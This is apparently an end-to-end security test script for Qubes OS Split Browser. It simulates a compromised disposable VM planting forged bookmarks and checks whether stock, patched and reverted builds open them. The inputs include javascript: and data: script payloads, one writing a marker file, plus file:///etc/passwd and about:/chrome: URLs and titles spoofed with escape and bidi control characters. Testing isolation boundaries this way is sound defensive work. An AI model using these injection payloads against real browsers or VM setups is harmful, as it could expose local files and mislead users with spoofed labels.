#!/usr/bin/env python3
import argparse
import subprocess
import time
from pathlib import Path

from PIL import Image

VM_DIR = Path("/srv/e2e/u53/vm")
OUT_DIR = Path("/srv/e2e/u53/results")
OUT_DIR.mkdir(parents=True, exist_ok=True)
MUX_SOCK = str(VM_DIR / "mux.sock")
PERSIST = "e2e-exp-u53-persist"
BM_FILE = "/home/user/.local/share/split-browser/bookmarks.tsv"

PRIV_ITEMS = [
    ("U53-A1 Bank Config", "about:config"),
    ("U53-A2 Mail Settings", "about:preferences"),
    ("U53-A3 Dev Portal", "about:debugging"),
    ("U53-A4 Help Desk", "about:support"),
    ("U53-C1 Bookmarks Sync", "chrome://browser/content/places/places.xhtml"),
    ("U53-C2 Account Prefs", "chrome://global/content/config.xhtml"),
    ("U53-R1 Module Docs", "resource://gre/modules/Subprocess.sys.mjs"),
    ("U53-F1 Tax Statement", "file:///etc/passwd"),
    ("U53-F2 Home Folder", "file:///home/user/"),
    ("U53-V1 Source View", "view-source:file:///etc/passwd"),
    ("U53-J1 JS Probe", "javascript:void(document.title='JS_RAN_'+(typeof IOUtils))"),
    ("U53-J2 JS Write", "javascript:IOUtils.writeUTF8('/tmp/SB_PWNED_u53','pwned');void(0)"),
    ("U53-D1 Data HTML", "data:text/html,<title>D1</title><script>document.title='DATA_RAN_'+(typeof IOUtils)</script>"),
]

SPOOF_ITEMS = [
    ("U53-S1 Bank\x1b[31mLogin\rFAKE\u202e", "https://evil.example/moc.knab-ym//:sptth"),
    ("U53-S2 Docs\u2028SecondLine\u061c\u200f", "https://evil.example/utf8-ctrl"),
]

LOCAL_OK = [
    "http://127.0.0.1:8000/page.html",
    "http://127.0.0.1:8000/my%20page.html",
]


class Logger:
    def __init__(self, path):
        self.fp = open(path, "a", encoding="utf-8")

    def log(self, msg):
        line = f"[{time.strftime('%H:%M:%S')}] {msg}"
        print(line, flush=True)
        self.fp.write(line + "\n")
        self.fp.flush()


LOG = None


def sh_quote(s):
    return "'" + s.replace("'", "'\"'\"'") + "'"


def dom0(cmd, inp=None, timeout=900, check=False, quiet=False):
    if not quiet:
        LOG.log(f"dom0$ {cmd}")
    stdin_kw = {"input": inp} if inp is not None else {"stdin": subprocess.DEVNULL}
    p = subprocess.run(
        ["ssh", "-F", "/dev/null", "-o", "BatchMode=yes", "-S", MUX_SOCK, "root@dom0", cmd],
        capture_output=True,
        timeout=timeout,
        **stdin_kw,
    )
    out = (p.stdout + p.stderr).decode("utf-8", "replace").rstrip()
    if out and not quiet:
        LOG.log(out)
    if check and p.returncode != 0:
        raise RuntimeError(f"dom0 cmd failed rc={p.returncode}: {cmd}\n{out}")
    return p.returncode, out


def qrun(vm, cmd, inp=None, timeout=900, user="user", check=False, quiet=True):
    label = "disposable" if vm.startswith("disp") else vm
    if not quiet:
        LOG.log(f"{label}$ {cmd}")
    rc, out = dom0(f"qvm-run -p -u {user} {vm} {sh_quote(cmd)}", inp=inp, timeout=timeout, quiet=True)
    if not quiet and out:
        LOG.log(out)
    if check and rc != 0:
        raise RuntimeError(f"{vm} cmd failed rc={rc}: {cmd}\n{out}")
    return rc, out


def qlog(vm, cmd, **kw):
    return qrun(vm, cmd, quiet=False, **kw)


def shot(name):
    ppm = OUT_DIR / f"{name}.ppm"
    png = OUT_DIR / f"{name}.png"
    subprocess.run(["python3", "/srv/e2e/scripts/qmp.py", "u53", "screendump", str(ppm)], check=True, stdout=subprocess.DEVNULL)
    im = Image.open(ppm)
    im.save(png)
    ppm.unlink(missing_ok=True)
    LOG.log(f"SHOT {png.name} size={im.size} colors={len(set(im.getdata()))}")
    return png


def list_disps(dvm_tpl):
    _, out = dom0("xl list | awk 'NR>1 && $1 ~ /^disp[0-9]+$/ {print $1}'", quiet=True)
    return [n for n in out.split() if n]


TEST_SERVER = r'''import hashlib, http.server, os, socketserver
os.makedirs('/tmp/www', exist_ok=True)
open('/tmp/www/page.html', 'w').write('<!doctype html><title>SB-HTTP-OK</title><h1>Split Browser test page</h1>')
open('/tmp/www/my page.html', 'w', encoding='utf-8').write('<!doctype html><meta charset="utf-8"><title>Qubes Café docs</title><h1>Page with a space in its name</h1>')
open('/tmp/www/login.html', 'w').write('<!doctype html><title>SB-LOGIN-PAGE</title><form method="GET" action="/submit"><input id="u" name="u" autofocus><input id="p" name="p" type="password"><button type="submit">Go</button></form>')
data = bytes((i * 37 + 13) & 255 for i in range(4096))
open('/tmp/www/file.sha256', 'w').write(hashlib.sha256(data).hexdigest() + '\n')
class H(http.server.SimpleHTTPRequestHandler):
    def __init__(self, *a, **kw):
        super().__init__(*a, directory='/tmp/www', **kw)
    def do_GET(self):
        if self.path.startswith('/submit'):
            open('/tmp/www/login_submit.log', 'a').write(self.path + '\n')
            body = b'<title>LOGIN-SUBMITTED</title><h1>submitted</h1>'
        elif self.path.startswith('/file.bin'):
            self.send_response(200)
            self.send_header('Content-Type', 'application/octet-stream')
            self.send_header('Content-Disposition', 'attachment; filename="file.bin"')
            self.send_header('Content-Length', str(len(data)))
            self.end_headers()
            self.wfile.write(data)
            return
        else:
            return super().do_GET()
        self.send_response(200)
        self.send_header('Content-Type', 'text/html')
        self.end_headers()
        self.wfile.write(body)
socketserver.TCPServer.allow_reuse_address = True
with socketserver.TCPServer(('127.0.0.1', 8000), H) as s:
    s.serve_forever()
'''


def wait_new_disp(dvm_tpl, before, timeout=900):
    t0 = time.time()
    disp = None
    while time.time() - t0 < timeout:
        cur = [d for d in list_disps(dvm_tpl) if d not in before]
        if cur:
            disp = cur[0]
            break
        time.sleep(5)
    if not disp:
        raise RuntimeError(f"timed out waiting for a new disposable from {dvm_tpl}")
    _, tpl = dom0(f"qvm-prefs {disp} template", quiet=True)
    LOG.log(f"new disposable {disp} (template {tpl.strip()}) after {int(time.time() - t0)}s")
    t1 = time.time()
    while time.time() - t1 < 1200:
        _, out = qrun(disp, "test -p /run/split-browser-disp/from-firefox && test -S /run/split-browser-disp/into-firefox && echo SB_SOCK_OK")
        if "SB_SOCK_OK" in out:
            break
        if disp not in list_disps(dvm_tpl):
            raise RuntimeError(f"{disp} went away before split-browser started (see sb.log in {PERSIST})")
        time.sleep(15)
    else:
        raise RuntimeError(f"split-browser sockets did not appear in {disp}")
    LOG.log(f"sb.js listening in {disp} after {int(time.time() - t0)}s")
    for fn in ("mn.py", "inspect_tabs.js"):
        dom0(f"qvm-run -p -u user {disp} 'cat > /tmp/{fn}' < /root/e2e-u53/{fn}", check=True, quiet=True)
    qrun(disp, "cat > /tmp/test_srv.py && (setsid nohup python3 /tmp/test_srv.py >/tmp/www.log 2>&1 </dev/null &)", inp=TEST_SERVER.encode())
    time.sleep(5)
    return disp


def launch(dvm_tpl, extra_prefs=()):
    dom0(f"qvm-prefs {PERSIST} default_dispvm {dvm_tpl}", check=True)
    prefs = [
        'pref("remote.prefs.recommended", false);',
        'pref("devtools.console.stdout.chrome", true);',
        'pref("browser.aboutwelcome.enabled", false);',
        'pref("network.proxy.no_proxies_on", "127.0.0.1, localhost");',
        'pref("network.proxy.allow_hijacking_localhost", false);',
        *extra_prefs,
    ]
    pref_args = " ".join(sh_quote("--pref=" + p) for p in prefs)
    script = f"#!/bin/bash\ncd ~\nexport DISPLAY=:0\nsetsid nohup split-browser {pref_args} >>~/sb.log 2>&1 </dev/null &\necho SB_LAUNCHED\n"
    qrun(PERSIST, "cat > ~/launch_u53.sh && chmod +x ~/launch_u53.sh", inp=script.encode(), check=True)
    before = set(list_disps(dvm_tpl))
    qlog(PERSIST, "~/launch_u53.sh", check=True)
    return wait_new_disp(dvm_tpl, before)


def stop(dvm_tpl):
    qrun(PERSIST, "pkill -f '/usr/bin/split-browser' ; pkill -f 'qrexec-client-vm -T' ; pkill -x rofi ; sleep 1; rm -f /run/split-browser/cmd-*; true")
    for _ in range(120):
        if not list_disps(dvm_tpl):
            break
        time.sleep(2)
    for d in list_disps(dvm_tpl):
        dom0(f"qvm-kill {d}", quiet=True)
    LOG.log(f"split-browser stopped; running disposables from {dvm_tpl}: {len(list_disps(dvm_tpl))}")


def fifo():
    _, out = qrun(PERSIST, "ls /run/split-browser/cmd-* 2>/dev/null | head -1")
    return out.strip()


def tabs(disp, tag):
    rc, out = qrun(disp, "timeout 240 python3 /tmp/mn.py /tmp/inspect_tabs.js", timeout=300)
    LOG.log(f"TABS[{tag}] rc={rc}\n{out}")
    (OUT_DIR / f"tabs-{tag}.json").write_text(out + "\n", encoding="utf-8")
    return out


def newtab(*urls):
    f = fifo()
    qlog(PERSIST, f"SB_CMD_INPUT={sh_quote(f)} split-browser-cmd newtab {' '.join(sh_quote(u) for u in urls)}; echo newtab_rc=$?")
    time.sleep(3)


def wait_title(disp, needle, timeout=180):
    t0 = time.time()
    while time.time() - t0 < timeout:
        _, out = qrun(disp, "export DISPLAY=:0; for w in $(xdotool search --onlyvisible --class firefox); do xdotool getwindowname $w; done")
        if needle in out:
            LOG.log(f"window title contains {needle!r} after {int(time.time() - t0)}s")
            return True
        time.sleep(3)
    LOG.log(f"WARN window title never contained {needle!r}")
    return False


def wait_store(needle, timeout=180):
    t0 = time.time()
    while time.time() - t0 < timeout:
        _, out = qrun(PERSIST, f"grep -c -F {sh_quote(needle)} {BM_FILE} 2>/dev/null || true")
        if out.strip().isdigit() and int(out.strip()) > 0:
            LOG.log(f"bookmarks.tsv contains {needle!r} after {int(time.time() - t0)}s")
            return True
        time.sleep(3)
    LOG.log(f"bookmarks.tsv does not contain {needle!r} after {timeout}s")
    return False


def ctrl_d(disp, url, title_needle, store_needle):
    newtab(url)
    wait_title(disp, title_needle)
    disp_key(disp, "ctrl+d")
    return wait_store(store_needle)


SELECT_TAB_JS = (
    "const g = Services.wm.getMostRecentWindow('navigator:browser').gBrowser;\n"
    "const t = g.tabs.find(t => t.linkedBrowser.currentURI.spec.startsWith('%s'));\n"
    "if (t) { g.selectedTab = t; return 'SELECTED ' + t.linkedBrowser.currentURI.spec; }\n"
    "return 'NO_TAB';\n"
)


def select_tab_shot(disp, prefix, name):
    qrun(disp, "cat > /tmp/select_tab.js", inp=(SELECT_TAB_JS % prefix).encode())
    qlog(disp, "timeout 240 python3 /tmp/mn.py /tmp/select_tab.js")
    time.sleep(4)
    shot(name)


def disp_key(disp, keys):
    qlog(disp, f"export DISPLAY=:0; w=$(xdotool search --onlyvisible --class firefox | tail -1); xdotool windowfocus $w 2>/dev/null; sleep 0.5; xdotool key --clearmodifiers {keys}; echo key_rc=$?")


def rofi_wid():
    _, out = qrun(PERSIST, "DISPLAY=:0 xdotool search --onlyvisible --name 'Split Browser' 2>/dev/null | tail -1")
    return out.strip() if out.strip().isdigit() else ""


def wait_rofi(timeout=90):
    t0 = time.time()
    while time.time() - t0 < timeout:
        wid = rofi_wid()
        if wid:
            time.sleep(1.5)
            return wid
        time.sleep(1)
    LOG.log("WARN rofi window did not appear")
    return ""


def rofi_select(wid, text):
    qlog(PERSIST, f"export DISPLAY=:0; xdotool windowfocus {wid}; sleep 0.4; xdotool type --delay 30 {sh_quote(text)}; sleep 0.8; xdotool key --clearmodifiers Return; echo rofi_select_rc=$?")
    time.sleep(3)


def rofi_escape(wid):
    qlog(PERSIST, f"export DISPLAY=:0; xdotool windowfocus {wid}; sleep 0.3; xdotool key --clearmodifiers Escape; echo rofi_escape_rc=$?")
    time.sleep(1.5)


def open_bookmark(text):
    f = fifo()
    qrun(PERSIST, f"(DISPLAY=:0 SB_CMD_INPUT={sh_quote(f)} setsid nohup split-browser-bookmark get >>/tmp/rofi_get.log 2>&1 </dev/null &)")
    wid = wait_rofi()
    if wid:
        rofi_select(wid, text)
    return bool(wid)


def inject(disp, items, huge=False, long_line=False, burst=0):
    lines = [f"bookmark\tadd\t{u}\t{t}\t{u}\t{t}\n" for t, u in items]
    if long_line:
        u = "http://127.0.0.1:8000/page.html?long=" + "A" * 40000
        t = "U53-L40K " + "B" * 40000
        lines.append(f"bookmark\tadd\t{u}\t{t}\t{u}\t{t}\n")
    if huge:
        u = "http://127.0.0.1:8000/page.html?huge=" + "H" * 200000
        lines.append(f"bookmark\tadd\t{u}\tU53-H200K\t{u}\tU53-H200K\n")
        lines.append("bookmark\tadd\thttp://127.0.0.1:8000/page.html?after-huge\tU53-AFTER-HUGE\thttp://127.0.0.1:8000/page.html?after-huge\tU53-AFTER-HUGE\n")
    for i in range(burst):
        u = f"http://127.0.0.1:8000/page.html?burst={i}"
        lines.append(f"bookmark\tadd\t{u}\tU53-BURST-{i:02d}\t{u}\tU53-BURST-{i:02d}\n")
    payload = "".join(lines).encode("utf-8")
    LOG.log(f"COMPROMISED-DISPOSABLE INJECT: {len(lines)} request lines, {len(payload)} bytes, written as user to /run/split-browser-disp/from-firefox")
    for ln in lines:
        LOG.log("  " + ascii(ln[:160]) + (f" ...({len(ln)} chars)" if len(ln) > 160 else ""))
    qlog(disp, "cat > /tmp/inj && cat /tmp/inj > /run/split-browser-disp/from-firefox; echo inject_rc=$?", inp=payload)
    time.sleep(10)


def show_store(tag):
    script = (
        "import sys\n"
        f"p='{BM_FILE}'\n"
        "try:\n"
        "    data=open(p,'rb').read()\n"
        "except FileNotFoundError:\n"
        "    print('NO_BOOKMARK_FILE'); sys.exit(0)\n"
        "lines=data.split(b'\\n')\n"
        "print('BYTES=%d LINES=%d' % (len(data), data.count(b'\\n')))\n"
        "for i,l in enumerate(lines):\n"
        "    if l:\n"
        "        s=l.decode('utf-8','replace')\n"
        "        print(i, len(s), ascii(s[:150]) + (' ...' if len(s) > 150 else ''))\n"
    )
    qrun(PERSIST, "cat > /tmp/show_store.py", inp=script.encode())
    rc, out = qrun(PERSIST, "python3 /tmp/show_store.py")
    LOG.log(f"BOOKMARKS.TSV[{tag}]\n{out}")
    return out


def set_utf8(on):
    if on:
        qrun(PERSIST, "mkdir -p /usr/local/etc/split-browser && printf 'SB_CHARSET=utf-8\\n' > /usr/local/etc/split-browser/20-utf-8.bash", user="root", check=True)
    else:
        qrun(PERSIST, "rm -f /usr/local/etc/split-browser/20-utf-8.bash", user="root", check=True)
    LOG.log(f"SB_CHARSET={'utf-8 (opt-in 20-utf-8.bash)' if on else 'ascii (default)'}")


def versions(disp):
    qlog(PERSIST, "rpm -q qubes-split-browser qubes-split-browser-disp rofi; sha256sum /usr/bin/split-browser /usr/bin/split-browser-bookmark /usr/bin/split-browser-login; ls /usr/local/etc/split-browser/ 2>/dev/null")
    qlog(disp, "(firefox --version 2>/dev/null || true); for f in /usr/local/share/split-browser-disp/firefox/sb.js /usr/share/split-browser-disp/firefox/sb.js; do [ -f $f ] && { sha256sum $f; grep -n Principal $f; break; }; done")


def restart(disp, dvm_tpl):
    before = set(list_disps(dvm_tpl))
    disp_key(disp, "ctrl+shift+u")
    newd = wait_new_disp(dvm_tpl, before)
    LOG.log("fresh disposable after a real Ctrl-Shift-U restart")
    return newd


def js_check(disp):
    qlog(disp, "ls -la /tmp/SB_PWNED_u53 2>&1; echo js_file_check_done")


def sb_log_tail(tag):
    rc, out = qrun(PERSIST, "grep -aE 'BAD_URI|Security|CheckLoadURI|not allowed|Not allowed|fixupAndLoadURI|Argument list too long|Unknown request' ~/sb.log | tail -n 40")
    LOG.log(f"SB.LOG[{tag}] security/console lines:\n{out}")


def phase_stock_ascii(dvm):
    qrun(PERSIST, "rm -f ~/.local/share/split-browser/bookmarks.tsv ~/sb.log /tmp/rofi_get.log")
    set_utf8(False)
    a = launch(dvm)
    versions(a)
    tabs(a, "stock-ascii-A-start")
    ctrl_d(a, LOCAL_OK[0], "SB-HTTP-OK", "page.html")
    show_store("stock-ascii-after-ctrl-d")
    inject(a, PRIV_ITEMS + SPOOF_ITEMS, huge=True, long_line=True, burst=5)
    show_store("stock-ascii-after-inject")
    b = restart(a, dvm)
    tabs(b, "stock-ascii-B-start")
    disp_key(b, "alt+b")
    wid = wait_rofi()
    if wid:
        shot("stock-ascii-chooser")
        rofi_escape(wid)
    stock_ascii_open(b, dvm)


def stock_ascii_open(b, dvm):
    for title, _ in PRIV_ITEMS:
        open_bookmark(title.split(" ")[0])
    open_bookmark("U53-AFTER-HUGE")
    time.sleep(10)
    tabs(b, "stock-ascii-B-after-open")
    js_check(b)
    shot("stock-ascii-browser-after-open")
    sb_log_tail("stock-ascii")
    stop(dvm)


def phase_utf8(variant, dvm):
    set_utf8(True)
    a = launch(dvm)
    versions(a)
    inject(a, SPOOF_ITEMS)
    ctrl_d(a, LOCAL_OK[1], "Caf", "my page")
    show_store(f"{variant}-utf8-after-inject")
    disp_key(a, "alt+b")
    wid = wait_rofi()
    if wid:
        qlog(PERSIST, f"export DISPLAY=:0; xdotool windowfocus {wid}; sleep 0.3; xdotool type --delay 30 U53-S; echo typed_filter")
        time.sleep(2)
        shot(f"{variant}-utf8-chooser")
        rofi_escape(wid)
    if open_bookmark("Caf"):
        time.sleep(5)
        tabs(a, f"{variant}-utf8-after-open-space-url")
    stop(dvm)
    set_utf8(False)


def phase_patched_ascii(dvm):
    qrun(PERSIST, "rm -f ~/sb.log /tmp/rofi_get.log")
    set_utf8(False)
    show_store("patched-ascii-start-poisoned-store-from-stock")
    a = launch(dvm)
    versions(a)
    inject(a, PRIV_ITEMS + SPOOF_ITEMS, huge=True, long_line=True, burst=5)
    time.sleep(20)
    show_store("patched-ascii-after-inject")
    ctrl_d(a, "http://127.0.0.1:8000/page.html?patched-ctrl-d", "SB-HTTP-OK", "patched-ctrl-d")
    show_store("patched-ascii-after-ctrl-d")
    b = restart(a, dvm)
    disp_key(b, "alt+b")
    wid = wait_rofi()
    if wid:
        shot("patched-ascii-chooser")
        rofi_escape(wid)
    for title in ("U53-A1", "U53-F1", "U53-J2"):
        open_bookmark(title)
    for _, url in PRIV_ITEMS:
        newtab(url)
    open_bookmark("patched-ctrl-d")
    time.sleep(8)
    tabs(b, "patched-ascii-B-after-open")
    js_check(b)
    shot("patched-ascii-browser-after-open")
    regression(b)
    sb_log_tail("patched-ascii")
    stop(dvm)


def regression(disp):
    LOG.log("=== REGRESSION: login autotype, download + Ctrl-Shift-S, print to PDF, multi-URL newtab ===")
    qlog(
        PERSIST,
        "mkdir -p ~/.local/share/split-browser/logins/u53site/fields && cd ~/.local/share/split-browser/logins/u53site && "
        "printf '^http://127.0.0.1:8000/login.html\\n' > urls.txt && printf 'alice' > fields/01-user.txt && printf 's3cr3tpass' > fields/02-pass.txt && "
        "find . -type f | sort",
    )
    newtab("http://127.0.0.1:8000/login.html")
    time.sleep(3)
    disp_key(disp, "ctrl+shift+Return")
    wid = wait_rofi()
    if wid:
        shot("patched-login-chooser")
        rofi_select(wid, "u53site")
    time.sleep(6)
    qlog(disp, "cat /tmp/www/login_submit.log 2>&1 || echo NO_LOGIN_SUBMIT")
    newtab("http://127.0.0.1:8000/file.bin")
    time.sleep(6)
    qlog(disp, "ls -la ~/Downloads/; sha256sum ~/Downloads/file.bin; cat /tmp/www/file.sha256")
    disp_key(disp, "ctrl+shift+s")
    time.sleep(8)
    shot("patched-ctrl-shift-s-filecopy-prompt")
    rc, out = dom0("ps -eo cmd | grep -E 'qrexec-policy-agent|qubes.Filecopy|policy' | grep -v grep | head -n 5")
    subprocess.run(["python3", "/srv/e2e/scripts/qmp.py", "u53", "cmd", '{"execute":"send-key","arguments":{"keys":[{"type":"qcode","data":"esc"}]}}'], stdout=subprocess.DEVNULL)
    time.sleep(3)
    print_js = (
        "const b = Services.wm.getMostRecentWindow('navigator:browser').gBrowser.selectedBrowser;\n"
        "const ps = Cc['@mozilla.org/gfx/printsettings-service;1'].getService(Ci.nsIPrintSettingsService).createNewPrintSettings();\n"
        "ps.outputDestination = Ci.nsIPrintSettings.kOutputDestinationFile;\n"
        "ps.toFileName = '/tmp/u53-print-test.pdf';\n"
        "ps.outputFormat = Ci.nsIPrintSettings.kOutputFormatPDF;\n"
        "ps.printSilent = true;\n"
        "return b.browsingContext.print(ps).then(() => 'PRINT_OK ' + b.currentURI.spec, e => 'PRINT_ERR ' + e);\n"
    )
    newtab("http://127.0.0.1:8000/page.html?print")
    time.sleep(3)
    qrun(disp, "cat > /tmp/print.js", inp=print_js.encode())
    qlog(disp, "timeout 240 python3 /tmp/mn.py /tmp/print.js; sleep 2; ls -la /tmp/u53-print-test.pdf && head -c 8 /tmp/u53-print-test.pdf; echo")
    newtab("http://127.0.0.1:8000/page.html?multi=1", "http://127.0.0.1:8000/my%20page.html")
    time.sleep(5)
    tabs(disp, "patched-regression-end")


def phase_revert_ascii(dvm):
    qrun(PERSIST, "rm -f ~/sb.log /tmp/rofi_get.log")
    set_utf8(False)
    show_store("revert-start")
    a = launch(dvm)
    versions(a)
    ctrl_d(a, "http://127.0.0.1:8000/page.html?baseline-stock", "SB-HTTP-OK", "baseline-stock")
    inject(a, [PRIV_ITEMS[0], PRIV_ITEMS[7], ("U53-RV Revert Bank", "about:preferences")])
    time.sleep(20)
    show_store("revert-after-inject")
    b = restart(a, dvm)
    for title in ("U53-A1", "U53-F1", "U53-RV", "baseline-stock"):
        open_bookmark(title)
    time.sleep(8)
    tabs(b, "revert-B-after-open")
    js_check(b)
    select_tab_shot(b, "about:config", "revert-about-config-tab")
    select_tab_shot(b, "file:///etc/passwd", "revert-file-passwd-tab")
    sb_log_tail("revert")
    stop(dvm)


ENGINE_NULL_JS = (
    "const g = Services.wm.getMostRecentWindow('navigator:browser').gBrowser;\n"
    "const p = Services.scriptSecurityManager.createNullPrincipal({});\n"
    "const out = [];\n"
    "for (const u of %s) {\n"
    "  try { g.addTab(u, {skipAnimation: true, triggeringPrincipal: p, fromExternal: true}); out.push('ADDED ' + u); }\n"
    "  catch (e) { out.push('THREW ' + u + ' ' + e); }\n"
    "}\n"
    "return out;\n"
)


def phase_revert_utf8(dvm):
    qrun(PERSIST, "rm -f ~/sb.log /tmp/rofi_get.log")
    set_utf8(True)
    show_store("revert-start")
    a = launch(dvm)
    versions(a)
    ctrl_d(a, LOCAL_OK[1], "Caf", "my page")
    inject(a, SPOOF_ITEMS)
    time.sleep(10)
    show_store("revert-after-inject")
    disp_key(a, "alt+b")
    wid = wait_rofi()
    if wid:
        qlog(PERSIST, f"export DISPLAY=:0; xdotool windowfocus {wid}; sleep 0.3; xdotool type --delay 30 U53-S; echo typed_filter")
        time.sleep(3)
        shot("revert-utf8-chooser")
        rofi_escape(wid)
    for title in ("U53-A1", "U53-F1", "Caf"):
        open_bookmark(title)
    time.sleep(10)
    tabs(a, "revert-after-open")
    js_check(a)
    select_tab_shot(a, "about:config", "revert-about-config-tab")
    select_tab_shot(a, "file:///etc/passwd", "revert-file-passwd-tab")
    sb_log_tail("revert")
    stop(dvm)
    set_utf8(False)


def phase_principal(label, dvm):
    qrun(PERSIST, "rm -f ~/sb.log")
    a = launch(dvm)
    versions(a)
    LOG.log("ARM 1: newtab through the installed sb.js (what opening a bookmark does)")
    for _, url in PRIV_ITEMS:
        newtab(url)
    for url in LOCAL_OK:
        newtab(url)
    time.sleep(15)
    tabs(a, f"{label}-sbjs-newtab")
    js_check(a)
    shot(f"{label}-sbjs-newtab")
    if "stock" in label:
        LOG.log("ARM 2: same URLs, same addTab parameters as the patched sb.js line, null principal (Marionette, same browser)")
        urls = [u for _, u in PRIV_ITEMS] + ["http://127.0.0.1:8000/page.html?engine-null"]
        js = ENGINE_NULL_JS % ("[" + ", ".join("'" + u.replace("\\", "\\\\").replace("'", "\\'") + "'" for u in urls) + "]")
        qrun(a, "cat > /tmp/engine_null.js", inp=js.encode())
        qlog(a, "timeout 300 python3 /tmp/mn.py /tmp/engine_null.js", timeout=400)
        time.sleep(15)
        tabs(a, f"{label}-engine-null")
        js_check(a)
        shot(f"{label}-engine-null")
    sb_log_tail(label)
    stop(dvm)


def main():
    global LOG
    ap = argparse.ArgumentParser()
    ap.add_argument("phase")
    ap.add_argument("--dvm", default="e2e-exp-u53-dvm")
    ap.add_argument("--persist", default="e2e-exp-u53-persist")
    args = ap.parse_args()
    global PERSIST
    PERSIST = args.persist
    LOG = Logger(OUT_DIR / f"{args.phase}.log")
    _, boot = dom0("cat /proc/sys/kernel/random/boot_id", quiet=True)
    _, host = dom0("hostname; rpm -q qubes-core-dom0 qubes-gui-daemon xen-hypervisor | tr '\\n' ' '", quiet=True)
    LOG.log(f"=== PHASE {args.phase} dvm={args.dvm} persist={PERSIST} lab=u53 (aws3, nested Qubes OS 4.3.2, KSM on at L0) dom0_boot_id={boot} dom0={host} ===")
    if args.phase == "stock-ascii":
        phase_stock_ascii(args.dvm)
    elif args.phase == "stock-ascii-open":
        running = list_disps(args.dvm)
        LOG.log(f"continuing in the running disposable {running} with the stock-ascii store")
        for fn in ("mn.py", "inspect_tabs.js"):
            dom0(f"qvm-run -p -u user {running[0]} 'cat > /tmp/{fn}' < /root/e2e-u53/{fn}", check=True, quiet=True)
        show_store("stock-ascii-before-open")
        stock_ascii_open(running[0], args.dvm)
    elif args.phase in ("stock-utf8", "patched-utf8"):
        phase_utf8(args.phase.split("-")[0], args.dvm)
    elif args.phase == "patched-ascii":
        phase_patched_ascii(args.dvm)
    elif args.phase == "revert-ascii":
        phase_revert_ascii(args.dvm)
    elif args.phase == "revert-utf8":
        phase_revert_utf8(args.dvm)
    elif args.phase.startswith("principal-"):
        phase_principal(args.phase, args.dvm)
    else:
        raise SystemExit(f"unknown phase {args.phase}")
    LOG.log(f"=== PHASE {args.phase} DONE ===")


if __name__ == "__main__":
    main()
